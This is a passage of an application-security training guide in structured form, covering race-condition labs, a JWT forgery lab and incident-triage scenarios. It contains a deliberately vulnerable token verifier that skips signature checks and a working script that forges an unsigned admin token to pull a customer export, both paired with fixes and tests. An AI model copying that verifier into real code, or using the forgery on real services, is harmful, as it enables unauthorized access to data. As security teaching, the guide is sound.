          "text": "Read the pairs. The check-then-act coupon was redeemed by all 20 requests, the conditional `UPDATE` by exactly one. Twenty read-modify-write withdrawals of 10 all succeeded and the balance only fell from 100 to 90, so 200 was paid out against 100 held; the atomic version let 10 succeed and stopped at 0. The webhook that checked before crediting credited 50 twenty times, 100 + 20 x 50 = 1,100, while inserting the event identifier first under the primary key credited once, 100 + 50 = 150. The atomic `UPDATE` works because Postgres re-evaluates the `WHERE` clause against the latest committed row after waiting for a concurrent writer, so the second writer matches zero rows and the application just reads the rowcount."
        },
        {
          "type": "p",
          "text": "**Break it on purpose.** Put the vulnerable check-then-act handler behind a threading lock, which fixes the single-process demo, then run it from two processes that each hold their own lock, as two application instances do. The script below does that with ten threads in each of two processes."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "lock_demo.py. Two processes, ten threads each, one lock per process. Each lock serialises its own threads, but nothing serialises the processes.",
          "source": "import multiprocessing as mp\nimport threading\n\nimport psycopg\n\nimport race_lab as lab\n\nTHREADS_PER_INSTANCE = 10\n\n\ndef instance(start, results):\n    lock = threading.Lock()\n    local = []\n\n    def handler():\n        with psycopg.connect(lab.DSN) as conn:\n            start.wait()\n            with lock:\n                local.append(lab.redeem_check_then_act(conn))\n\n    threads = [threading.Thread(target=handler) for _ in range(THREADS_PER_INSTANCE)]\n    for t in threads:\n        t.start()\n    for t in threads:\n        t.join()\n    results.put(sum(local))\n\n\nif __name__ == \"__main__\":\n    with psycopg.connect(lab.DSN, autocommit=True) as conn:\n        conn.execute(lab.SETUP)\n    start = mp.Barrier(2 * THREADS_PER_INSTANCE)\n    results = mp.Queue()\n    procs = [mp.Process(target=instance, args=(start, results)) for _ in range(2)]\n    for p in procs:\n        p.start()\n    for p in procs:\n        p.join()\n    wins = [results.get(), results.get()]\n    print(f\"two app instances, each with its own lock: redemptions per instance {wins}, total {sum(wins)}\")"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. One redemption per instance, two in total, for a coupon that is supposed to be single-use. Symptom: the count equals the number of instances. Cause: the lock lives in process memory, the database state is shared. Fix: put the claim in the database, as in redeem_atomic.",
          "source": "two app instances, each with its own lock: redemptions per instance [1, 1], total 2"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "Cleanup. The container was started with --rm, so stopping it removes it.",
          "source": "docker rm -f appsec-pg\ncd .. && rm -r lab3"
        }
      ]
    },
    {
      "id": "lab-4-forge-a-token-and-write-the-tests",
      "title": "Lab 4: Forge a token, then write the negative tests",
      "blocks": [
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: time and prerequisites",
          "text": "About 20 minutes. Python 3.12 with Flask, PyJWT, cryptography and pytest. No Docker. The identity provider is a function holding a fresh RSA key in memory; no real keys or tokens are involved."
        },
        {
          "type": "p",
          "text": "Goal: forge an administrator token against a verifier that only decodes, write the five negative tests every JWT verifier needs, and fix the verifier so they pass."
        },
        {
          "type": "list",
          "ordered": true,
          "items": [
            "Create a directory lab4 and save the listings below.",
            "Read api_vuln.py. It checks expiry, which looks careful, but never verifies the signature.",
            "Run bash run_lab4.sh: tests against the vulnerable verifier, tests against the fixed one, then the forgery by hand.",
            "Find the fault: in the vulnerable run, one of the five bad-token tests passed. Work out which and why."
          ]
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "idp.py. A stand-in identity provider. mint() builds a signed RS256 token with issuer, audience, subject, role and expiry.",
          "source": "import time\n\nimport jwt\nfrom cryptography.hazmat.primitives import serialization\nfrom cryptography.hazmat.primitives.asymmetric import rsa\n\nISSUER, AUDIENCE = \"https://idp.example.com\", \"task-api\"\n_private = rsa.generate_private_key(public_exponent=65537, key_size=2048)\nPUBLIC_PEM = _private.public_key().public_bytes(\n    serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo\n)\n\n\ndef mint(sub, role, **overrides):\n    claims = {\"sub\": sub, \"role\": role, \"iss\": ISSUER, \"aud\": AUDIENCE, \"exp\": int(time.time()) + 300}\n    return jwt.encode({**claims, **overrides}, _private, algorithm=\"RS256\")"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "api_vuln.py. jwt.decode with verify_signature False, then an expiry check. The expiry check is why it survives a casual review.",
          "source": "import time\n\nimport jwt\nfrom flask import Flask, jsonify, request\n\nfrom idp import PUBLIC_PEM  # noqa: F401  (the key exists, the code just never uses it)\n\napp = Flask(__name__)\n\n\ndef authenticate():\n    token = request.headers.get(\"Authorization\", \"\").removeprefix(\"Bearer \")\n    claims = jwt.decode(token, options={\"verify_signature\": False})\n    if claims[\"exp\"] < time.time():\n        raise ValueError(\"expired\")\n    return claims\n\n\n@app.get(\"/admin/export\")\ndef export():\n    try:\n        claims = authenticate()\n    except Exception:\n        return jsonify(error=\"unauthenticated\"), 401\n    if claims[\"role\"] != \"admin\":\n        return jsonify(error=\"forbidden\"), 403\n    return jsonify(export=\"all customer rows\", as_user=claims[\"sub\"])"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "api_fixed.py. The algorithm list is pinned, issuer and audience must match, and exp, iss, aud and sub must be present.",
          "source": "import jwt\nfrom flask import Flask, jsonify, request\n\nfrom idp import AUDIENCE, ISSUER, PUBLIC_PEM\n\napp = Flask(__name__)\n\n\ndef authenticate():\n    token = request.headers.get(\"Authorization\", \"\").removeprefix(\"Bearer \")\n    return jwt.decode(\n        token, PUBLIC_PEM, algorithms=[\"RS256\"], issuer=ISSUER, audience=AUDIENCE,\n        options={\"require\": [\"exp\", \"iss\", \"aud\", \"sub\"]},\n    )\n\n\n@app.get(\"/admin/export\")\ndef export():\n    try:\n        claims = authenticate()\n    except jwt.PyJWTError:\n        return jsonify(error=\"unauthenticated\"), 401\n    if claims[\"role\"] != \"admin\":\n        return jsonify(error=\"forbidden\"), 403\n    return jsonify(export=\"all customer rows\", as_user=claims[\"sub\"])"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "test_jwt_api.py. Five forged or misissued tokens must each give 401, a genuine admin token 200, a genuine member token 403. The tokens are built by the test, not copied from anywhere.",
          "source": "import importlib\nimport os\nimport time\n\nimport jwt\nimport pytest\nfrom cryptography.hazmat.primitives.asymmetric import rsa\n\nimport idp\n\nmodule = importlib.import_module(os.environ.get(\"APP_MODULE\", \"api_fixed\"))\nattacker_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)\n\n\ndef claims(**overrides):\n    base = {\"sub\": \"mallory\", \"role\": \"admin\", \"iss\": idp.ISSUER, \"aud\": idp.AUDIENCE, \"exp\": int(time.time()) + 300}\n    return {**base, **overrides}\n\n\nBAD_TOKENS = {\n    \"unsigned\": lambda: jwt.encode(claims(), key=None, algorithm=\"none\"),\n    \"attacker_key\": lambda: jwt.encode(claims(), attacker_key, algorithm=\"RS256\"),\n    \"wrong_audience\": lambda: idp.mint(\"mallory\", \"admin\", aud=\"billing-api\"),\n    \"expired\": lambda: idp.mint(\"mallory\", \"admin\", exp=int(time.time()) - 60),\n    \"wrong_issuer\": lambda: idp.mint(\"mallory\", \"admin\", iss=\"https://evil.example\"),\n}\n\n\n@pytest.fixture\ndef client():\n    return module.app.test_client()\n\n\n@pytest.mark.parametrize(\"name\", BAD_TOKENS)\ndef test_forged_or_misissued_token_is_rejected(client, name):\n    resp = client.get(\"/admin/export\", headers={\"Authorization\": f\"Bearer {BAD_TOKENS[name]()}\"})\n    assert resp.status_code == 401\n\n\ndef test_genuine_admin_token_is_accepted(client):\n    resp = client.get(\"/admin/export\", headers={\"Authorization\": f\"Bearer {idp.mint('root', 'admin')}\"})\n    assert resp.status_code == 200\n\n\ndef test_genuine_member_token_is_forbidden(client):\n    resp = client.get(\"/admin/export\", headers={\"Authorization\": f\"Bearer {idp.mint('ada', 'member')}\"})\n    assert resp.status_code == 403"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "run_lab4.sh",
          "source": "echo '=== tests against the vulnerable verifier'\nAPP_MODULE=api_vuln pytest -q --tb=no -rf 2>&1 | tail -8\necho '=== tests against the fixed verifier'\npytest -q --tb=no 2>&1 | tail -3\n\necho '=== the forgery, by hand'\nflask --app api_vuln run --port 5193 >/dev/null 2>&1 &\nAPI_PID=$!\nsleep 1.5\nFORGED=$(python -c \"\nimport jwt, time\nprint(jwt.encode({'sub':'mallory','role':'admin','exp':int(time.time())+999999}, key=None, algorithm='none'))\")\npython -c \"import jwt, sys; print('token header:', jwt.get_unverified_header(sys.argv[1]))\" \"$FORGED\"\ncurl -s -H \"Authorization: Bearer $FORGED\" http://127.0.0.1:5193/admin/export\nkill $API_PID; wait $API_PID 2>/dev/null"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Against the vulnerable verifier, four of the five bad tokens were accepted, and the forgery returned the admin export for user mallory. The fixed verifier passed all seven tests.",
          "source": "=== tests against the vulnerable verifier\nFFF.F..                                                                  [100%]\n=========================== short test summary info ============================\nFAILED test_jwt_api.py::test_forged_or_misissued_token_is_rejected[unsigned]\nFAILED test_jwt_api.py::test_forged_or_misissued_token_is_rejected[attacker_key]\nFAILED test_jwt_api.py::test_forged_or_misissued_token_is_rejected[wrong_audience]\nFAILED test_jwt_api.py::test_forged_or_misissued_token_is_rejected[wrong_issuer]\n4 failed, 3 passed in 0.67s\n=== tests against the fixed verifier\n.......                                                                  [100%]\n7 passed in 0.57s\n=== the forgery, by hand\ntoken header: {'alg': 'none', 'typ': 'JWT'}\n{\"as_user\":\"mallory\",\"export\":\"all customer rows\"}"
        },
        {
          "type": "p",
          "text": "**Find the fault** in the vulnerable run: the expired-token test passed, which means that token was correctly rejected, because the vulnerable code does check `exp`. That is the trap. The code looked careful and handled the one case a reviewer would think of, while the signature, issuer and audience went unchecked, which is why the negative tests must include all five. Run the test file against any verifier you inherit."
        },
        {
          "type": "p",
          "text": "**Break it on purpose.** In api_fixed.py, allow HS256 as well, then build a token signed with HMAC using the public key as the secret and send it. PyJWT 2.15.1 refuses to sign such a token (`InvalidKeyError`, as in the tokens demo), so compute the HMAC by hand. The library defaults helped you; the explicit algorithm list is the control you own. This variation was not run for the guide. Revert it afterwards."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "Cleanup. run_lab4.sh stops its own servers. Check that nothing is left on ports 5193 and 5194, then delete the directory.",
          "source": "lsof -nP -iTCP:5193-5194 -sTCP:LISTEN\ncd .. && rm -r lab4"
        }
      ]
    },
    {
      "id": "field-troubleshooting",
      "title": "Field troubleshooting: four scenarios from logs and headers",
      "blocks": [
        {
          "type": "p",
          "text": "These scenarios use sample logs generated by a script, so every number is reproducible. The method is the same each time: confirm from evidence, contain, scope, then fix with a test. Do not start by editing code."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "make_logs.py. Generates a 3,400-line access log (one user walking sequential export IDs, hidden among ordinary traffic), a 6,000-line login log and an exports table in SQLite.",
          "source": "import json\nimport random\nimport sqlite3\n\nrandom.seed(7)\n\ndb = sqlite3.connect(\"exports.db\")\ndb.executescript(\"DROP TABLE IF EXISTS exports; CREATE TABLE exports (id INTEGER PRIMARY KEY, tenant TEXT);\")\ntenants = [f\"t{n}\" for n in range(1, 41)]\nfor export_id in range(1, 501):\n    db.execute(\"INSERT INTO exports VALUES (:id, :tenant)\", {\"id\": export_id, \"tenant\": tenants[export_id % 40]})\ndb.commit()\nowner = dict(db.execute(\"SELECT id, tenant FROM exports\"))\nby_tenant = {}\nfor export_id, tenant in owner.items():\n    by_tenant.setdefault(tenant, []).append(export_id)\n\nwith open(\"access.log\", \"w\") as log:\n    for _ in range(3000):\n        tenant = random.choice(tenants)\n        user = f\"u_{tenant}_{random.randint(1, 5)}\"\n        export_id = random.choice(by_tenant[tenant])\n        log.write(json.dumps({\"user_id\": user, \"tenant\": tenant, \"path\": f\"/exports/{export_id}\", \"status\": 200}) + \"\\n\")\n    for export_id in range(1, 401):\n        log.write(json.dumps({\"user_id\": \"u_t9_3\", \"tenant\": \"t9\", \"path\": f\"/exports/{export_id}\", \"status\": 200}) + \"\\n\")\n\nwith open(\"auth.log\", \"w\") as log:\n    for i in range(6000):\n        ip = f\"198.{random.randint(18, 19)}.{random.randint(0, 255)}.{random.randint(1, 254)}\"\n        ok = random.random() < 0.015\n        log.write(json.dumps({\"ip\": ip, \"email\": f\"user{random.randint(1, 90000)}@mail.example\", \"ok\": ok,\n                              \"ua\": \"python-requests/2.31\" if random.random() < 0.97 else \"Mozilla/5.0\"}) + \"\\n\")"
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Scenario 1: a researcher reports reading other customers' exports",
          "text": "Symptom: a bug bounty email says other tenants' exports are readable, and the logs suggest someone found it first. First three commands: the jq pipeline below to count distinct export IDs per user, a join of the touched IDs against the owner table, and a log snapshot before anything rotates. What they tell you: one user touched 402 distinct export IDs where the next busiest touched 13, and 390 of the 402 belonged to 39 other tenants, so this was walked, not a handful of lookups. Root cause: the route authenticated the caller and never checked the object's tenant. Fix: contain first by disabling the route or adding a gateway rule, preserve the logs, and bring in legal and privacy now, because notification clocks such as GDPR's 72 hours (where it applies) run from awareness, not root cause. Then ship a tenant-scoped query with a cross-tenant regression test and search sibling endpoints. Do not rotate every secret on reflex: an authorization bug exposed no credential. Prevention: Lab 1's tests generated from the router, plus row-level security."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "field/incident.sh. First command: distinct IDs per user. Second: join the touched IDs against the owner table.",
          "source": "echo '--- distinct export IDs fetched per user, top 3'\njq -r 'select(.path | startswith(\"/exports/\")) | [.user_id, .path] | @tsv' access.log \\\n  | sort -u | cut -f1 | sort | uniq -c | sort -rn | head -3\n\necho '--- who owns the objects that u_t9_3 (tenant t9) read'\njq -r 'select(.user_id == \"u_t9_3\") | .path | ltrimstr(\"/exports/\") | tonumber' access.log | sort -un > touched_ids.txt\npython - <<'PY'\nimport sqlite3\n\nowner = dict(sqlite3.connect(\"exports.db\").execute(\"SELECT id, tenant FROM exports\"))\ntouched = [int(line) for line in open(\"touched_ids.txt\")]\nforeign = {owner[i] for i in touched if owner[i] != \"t9\"}\nforeign_reads = sum(1 for i in touched if owner[i] != \"t9\")\nprint(f\"distinct objects read: {len(touched)}, owned by other tenants: {foreign_reads}, tenants affected: {len(foreign)}\")\nPY"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output on the generated logs.",
          "source": "--- distinct export IDs fetched per user, top 3\n 402 u_t9_3\n  13 u_t4_2\n  13 u_t3_1\n--- who owns the objects that u_t9_3 (tenant t9) read\ndistinct objects read: 402, owned by other tenants: 390, tenants affected: 39"
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Scenario 2: login traffic spikes and per-IP limits stay quiet",
          "text": "Symptom: thousands of failed logins a minute, a few successes, and the per-IP limit never fires. First three commands: count failures versus successes, find the busiest single IP, count distinct IPs and emails. What they tell you: 5,923 failures and 77 successes is 77 / 6,000 = 1.3 percent success, the busiest IP made only 3 attempts, 5,850 IPs sent 6,000 attempts (about 1.03 each), 5,816 distinct emails were tried and 97 percent of requests share one script user agent. That is credential stuffing. Root cause: reused passwords leaked elsewhere, and limits keyed on IP or account that this shape stays under. Fix: force resets and MFA on the accounts that succeeded, add a global failure-rate alert, challenge the shared client fingerprint, check new passwords against breached lists. Prevention: layered limits and MFA; avoid hard lockout, which attackers can use against victims."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "field/stuffing.sh",
          "source": "echo '--- failures, successes'\njq -r 'if .ok then \"success\" else \"failure\" end' auth.log | sort | uniq -c\necho '--- most attempts from any single IP'\njq -r .ip auth.log | sort | uniq -c | sort -rn | head -1\necho '--- distinct source IPs, distinct emails tried'\njq -r .ip auth.log | sort -u | wc -l\njq -r .email auth.log | sort -u | wc -l\necho '--- user agents'\njq -r .ua auth.log | sort | uniq -c | sort -rn"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output on the generated login log.",
          "source": "--- failures, successes\n5923 failure\n  77 success\n--- most attempts from any single IP\n   3 198.18.230.54\n--- distinct source IPs, distinct emails tried\n    5850\n    5816\n--- user agents\n5830 python-requests/2.31\n 170 Mozilla/5.0"
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Scenario 3: the frontend gets a CORS error from staging",
          "text": "Symptom: the browser blocks calls from https://staging.example.com. First three commands: send the preflight by hand with curl, read only the status and access-control headers, then compare with the production origin. What they tell you: the preflight returned 200 with Vary but no Access-Control-Allow-Origin, so the server did not reject the request, it did not grant the origin. Root cause: the origin is not on the allowlist. Fix: add that exact origin, nothing broader; do not reflect Origin or use a wildcard with credentials to make the error go away. Prevention: keep the list in per-environment configuration and keep Vary: Origin."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "field/cors_app.py. Allowlist CORS applied in after_request so that preflight OPTIONS responses carry the headers too. EXTRA_ORIGINS adds origins per environment.",
          "source": "import os\n\nfrom flask import Flask, jsonify, request\n\napp = Flask(__name__)\nALLOWED_ORIGINS = {\"https://app.example.com\", *os.environ.get(\"EXTRA_ORIGINS\", \"\").split()}\n\n\n@app.get(\"/api/tasks\")\ndef tasks():\n    return jsonify([])\n\n\n@app.after_request\ndef cors(resp):\n    origin = request.headers.get(\"Origin\")\n    resp.headers[\"Vary\"] = \"Origin\"\n    if origin in ALLOWED_ORIGINS:\n        resp.headers[\"Access-Control-Allow-Origin\"] = origin\n        resp.headers[\"Access-Control-Allow-Credentials\"] = \"true\"\n        if request.method == \"OPTIONS\":\n            resp.headers[\"Access-Control-Allow-Methods\"] = \"GET, POST, PATCH\"\n            resp.headers[\"Access-Control-Allow-Headers\"] = \"authorization, content-type\"\n    return resp"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "field/cors.sh",
          "source": "preflight() {\n  curl -s -i -X OPTIONS http://127.0.0.1:5195/api/tasks \\\n    -H 'Origin: https://staging.example.com' \\\n    -H 'Access-Control-Request-Method: GET' \\\n    -H 'Access-Control-Request-Headers: authorization' | grep -iE '^(HTTP|access-control|vary)'\n}\nflask --app cors_app run --port 5195 >/dev/null 2>&1 &\nPID=$!; sleep 1.5\necho '--- before: staging origin not on the allowlist'\npreflight\nkill $PID; wait $PID 2>/dev/null\nEXTRA_ORIGINS='https://staging.example.com' flask --app cors_app run --port 5195 >/dev/null 2>&1 &\nPID=$!; sleep 1.5\necho '--- after: origin added to the allowlist'\npreflight\nkill $PID; wait $PID 2>/dev/null"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Before the fix the preflight has no Access-Control-Allow-Origin. After adding the staging origin, it carries the origin, credentials, methods and headers.",
          "source": "--- before: staging origin not on the allowlist\nHTTP/1.1 200 OK\r\nVary: Origin\r\n--- after: origin added to the allowlist\nHTTP/1.1 200 OK\r\nVary: Origin\r\nAccess-Control-Allow-Origin: https://staging.example.com\r\nAccess-Control-Allow-Credentials: true\r\nAccess-Control-Allow-Methods: GET, POST, PATCH\r\nAccess-Control-Allow-Headers: authorization, content-type"
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Scenario 4: the scanner reports a critical CVE in an old pin",
          "text": "Symptom: SCA flags pyyaml 5.3.1 with an advisory and the fix is a major bump. First three commands: re-run the audit for that package, search the code for calls into its loading functions, and check where the pin comes from. What they tell you: one advisory with fixed version 5.4, and one call site in the demo script, so treat it as reachable until the advisory text proves otherwise. Root cause: a dependency pinned years ago. Fix: upgrade, or record a time-boxed exception with an owner and review date plus a mitigation such as safe loading. Prevention: automated update pull requests, an SCA gate that fails on new high-severity findings, a defined patch time for criticals."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "field/triage.sh",
          "source": "echo '--- scanner finding'\npip-audit -r old-requirements.txt --no-deps --disable-pip 2>/dev/null | awk '$1 == \"pyyaml\" && !seen[$0]++'\necho '--- is the vulnerable API reachable from our code'\ngrep -rn --include='*.py' -E 'yaml\\.(load|full_load|unsafe_load)\\(' . || echo '(no call sites)'\necho '--- which package pulls it in'\ngrep -n -i pyyaml old-requirements.txt"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. The advisory identifier and fixed version come from the database at the time of the run.",
          "source": "--- scanner finding\npyyaml   5.3.1   PYSEC-2021-142  5.4\n--- is the vulnerable API reachable from our code\n./data_demo.py:23:print(\"yaml.Loader     :\", yaml.load(doc, Loader=yaml.Loader), \"<- an attacker-named function ran\")\n--- which package pulls it in\n3:pyyaml==5.3.1"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "Cleanup for the field scenarios.",
          "source": "cd .. && rm -r field"
        }
      ]
    }
  ],
  "sources": [
    {
      "title": "OWASP Top 10:2025",
      "url": "https://top10.owasp.org/2025",
      "note": "Ten category names in the mental-model table."
    },
    {
      "title": "OWASP Top 10:2025 A01 Broken Access Control",
      "url": "https://top10.owasp.org/2025/A01_2025-Broken_Access_Control/",
      "note": "Lists SSRF (CWE-918) and CSRF among the notable weaknesses of the category."
    },
    {
      "title": "OWASP Password Storage Cheat Sheet",
      "url": "https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html",
      "note": "Argon2id, bcrypt and scrypt minimums."
    },
    {
      "title": "AWS EC2: Use the Instance Metadata Service to access instance metadata",
      "url": "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html",
      "note": "IMDSv2 token flow, TTL range, X-Forwarded-For rejection, hop limit 1, 401 without a token."
    },
    {
      "title": "OWASP SSRF Prevention Cheat Sheet",
      "url": "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html",
      "note": "Allowlists, normalisation, redirects, pinning the validated IP, blocking 169.254.0.0/16."
    },
    {
      "title": "PostgreSQL 16 documentation: Row Security Policies",
      "url": "https://www.postgresql.org/docs/16/ddl-rowsecurity.html",
      "note": "Owner bypass and FORCE ROW LEVEL SECURITY, BYPASSRLS roles, default-deny when no policy exists."
    },
    {
      "title": "OWASP Cross-Site Request Forgery Prevention Cheat Sheet",
      "url": "https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html",
      "note": "Fetch Metadata with Origin fallback, synchroniser tokens, SameSite, XSS defeating CSRF defences."
    },
    {
      "title": "MDN: Set-Cookie header",
      "url": "https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie",
      "note": "SameSite values, Lax-by-default caveats, __Host- prefix requirements."
    },
    {
      "title": "MDN: Content Security Policy",
      "url": "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP",
      "note": "Nonce-based strict CSP, strict-dynamic, Report-Only mode."
    },
    {
      "title": "RFC 8725: JSON Web Token Best Current Practices",
      "url": "https://www.rfc-editor.org/rfc/rfc8725",
      "note": "Algorithm pinning, issuer and audience checks, jku and x5u, key confusion."
    },
    {
      "title": "RFC 9700: Best Current Practice for OAuth 2.0 Security",
      "url": "https://www.rfc-editor.org/rfc/rfc9700",
      "note": "Exact redirect matching, PKCE, implicit grant, state."
    },
    {
      "title": "RFC 7636: Proof Key for Code Exchange",
      "url": "https://www.rfc-editor.org/rfc/rfc7636",
      "note": "S256 definition and the Appendix B verifier and challenge pair the demo reproduces."
    },
    {
      "title": "PortSwigger Web Security Academy: Race conditions",
      "url": "https://portswigger.net/web-security/race-conditions",
      "note": "Limit-overrun races, single-packet attack, atomic mitigation."
    },
    {
      "title": "ZAP baseline scan documentation",
      "url": "https://www.zaproxy.org/docs/docker/baseline-scan/",
      "note": "Passive baseline behaviour, exit codes, config file. The scan was not run."
    },
    {
      "title": "Bandit 1.9.4 and pip-audit 2.10.1 (tool runs)",
      "note": "Tool runs in the tooling section and Lab 1; no documentation page is linked."
    },
    {
      "title": "Lab outputs",
      "note": "All demo and lab outputs were produced on macOS with Python 3.12.2 and Docker 29.0.1 running postgres:16-alpine. Not run: ZAP baseline, real browser behaviour, the HS256 variation in Lab 4, and any real cloud metadata service. The GDPR 72-hour figure is stated from general knowledge of Article 33 and was not checked against the regulation text for this guide."
    }
  ]
}
